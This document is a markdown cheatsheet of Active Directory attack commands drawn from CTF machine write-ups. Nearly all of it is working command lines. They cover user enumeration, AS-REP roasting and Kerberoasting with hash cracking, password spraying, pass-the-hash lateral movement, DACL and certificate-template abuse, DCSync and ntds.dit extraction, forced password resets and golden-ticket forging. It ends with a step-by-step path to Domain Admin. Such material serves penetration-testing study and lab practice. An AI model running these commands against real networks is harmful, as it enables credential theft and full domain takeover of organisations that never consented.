# Active Directory Cheatsheet
> Attack patterns from 0xdf (Forest, Sauna, Blackfield, Escape, Authority, Cicada)

---

## Enumeration

```bash
# RID Cycling (enumerate users without creds)
crackmapexec smb <DC_IP> -u '' -p '' --rid-brute

# Kerbrute user enum
kerbrute userenum -d <domain> --dc <DC_IP> users.txt

# LDAP dump
ldapsearch -x -H ldap://<DC_IP> -b "DC=domain,DC=local"
ldapsearch -x -H ldap://<DC_IP> -D "<user>@<domain>" -w '<pass>' -b "DC=domain,DC=local"

# BloodHound collection
bloodhound-python -d <domain> -u <user> -p <pass> -ns <DC_IP> -c all
# Or on target: .\SharpHound.exe -c all
```

---

## Initial Access

### AS-REP Roasting (no pre-auth required)
```bash
# Find vulnerable accounts
GetNPUsers.py <domain>/ -no-pass -usersfile users.txt -dc-ip <DC_IP>

# Crack the hash
hashcat -m 18200 hash.txt rockyou.txt
john hash.txt --wordlist=rockyou.txt
```

### Kerberoasting (need any valid account)
```bash
# Request TGS tickets
GetUserSPNs.py <domain>/<user>:<pass> -dc-ip <DC_IP> -request

# Crack
hashcat -m 13100 hash.txt rockyou.txt
```

### Password Spraying
```bash
# Username = password spray (common in CTFs!)
crackmapexec smb <DC_IP> -u users.txt -p users.txt --no-bruteforce

# Single password spray
crackmapexec smb <DC_IP> -u users.txt -p 'Welcome1!'
kerbrute passwordspray -d <domain> --dc <DC_IP> users.txt 'Welcome1!'
```

---

## Lateral Movement

```bash
# WinRM (port 5985)
evil-winrm -i <IP> -u <user> -p <pass>
evil-winrm -i <IP> -u <user> -H <NT_hash>

# PsExec
psexec.py <domain>/<user>:<pass>@<IP>
psexec.py <domain>/<user>@<IP> -hashes :<NT_hash>

# WMIexec
wmiexec.py <domain>/<user>:<pass>@<IP>

# SMBexec
smbexec.py <domain>/<user>:<pass>@<IP>

# Pass-the-Hash
crackmapexec smb <IP> -u <user> -H <NT_hash>
```

---

## Privilege Escalation in AD

### GenericAll / WriteDACL (from Forest)
```bash
# Add user to group
net rpc group addmem "Domain Admins" <user> -U <domain>/<user>%<pass> -S <DC_IP>

# Or grant DCSync rights
$cred = New-Object System.Management.Automation.PSCredential('<domain>\<user>', (ConvertTo-SecureString '<pass>' -AsPlainText -Force))
Add-DomainObjectAcl -Credential $cred -TargetIdentity "DC=domain,DC=local" -PrincipalIdentity <user> -Rights DCSync
```

### DCSync (need Replication rights)
```bash
secretsdump.py <domain>/<user>:<pass>@<DC_IP>
secretsdump.py <domain>/<user>@<DC_IP> -hashes :<NT_hash>
# Dumps all domain hashes including krbtgt and Administrator
```

### ADCS / Certificate Abuse (from Escape, Authority)
```bash
# Find vulnerable templates
certipy find -u <user>@<domain> -p <pass> -dc-ip <DC_IP> -vulnerable

# ESC1: Request cert as another user
certipy req -u <user>@<domain> -p <pass> -ca <CA_NAME> -template <template> -upn administrator@<domain>

# Authenticate with certificate
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>
```

### GMSA Password Recovery (from Search)
```bash
# Read msDS-ManagedPassword
python3 gMSADumper.py -u <user> -p <pass> -d <domain>
```

### SeBackupPrivilege (from Blackfield)
```bash
# Copy ntds.dit
robocopy /b C:\Windows\NTDS . ntds.dit
reg save HKLM\SYSTEM system.bak

# Extract hashes offline
secretsdump.py -ntds ntds.dit -system system.bak LOCAL
```

### Password Reset over RPC (from Blackfield)
```bash
net rpc password <target_user> 'NewPass123!' -U <domain>/<user>%<pass> -S <DC_IP>
# Or
rpcclient -U '<domain>/<user>%<pass>' <DC_IP> -c "setuserinfo2 <target_user> 23 'NewPass123!'"
```

---

## Post-Exploitation

```bash
# Dump all hashes
secretsdump.py <domain>/administrator@<DC_IP> -hashes :<NT_hash>

# Golden Ticket (need krbtgt hash)
ticketer.py -nthash <krbtgt_hash> -domain-sid <SID> -domain <domain> administrator

# Pass the Ticket
export KRB5CCNAME=administrator.ccache
psexec.py -k -no-pass <domain>/administrator@<DC_IP>
```

---

## Quick Attack Path

```
1. Enumerate users (RID cycling / Kerbrute)
2. AS-REP Roast (accounts without pre-auth)
3. Password spray (username=password, common passwords)
4. With any valid creds:
   - Kerberoast → crack service account hashes
   - BloodHound → find attack paths
   - LDAP dump → find more info (descriptions with passwords)
5. Escalate via: GenericAll, WriteDACL, ADCS, DCSync
6. Domain Admin → secretsdump all hashes
```
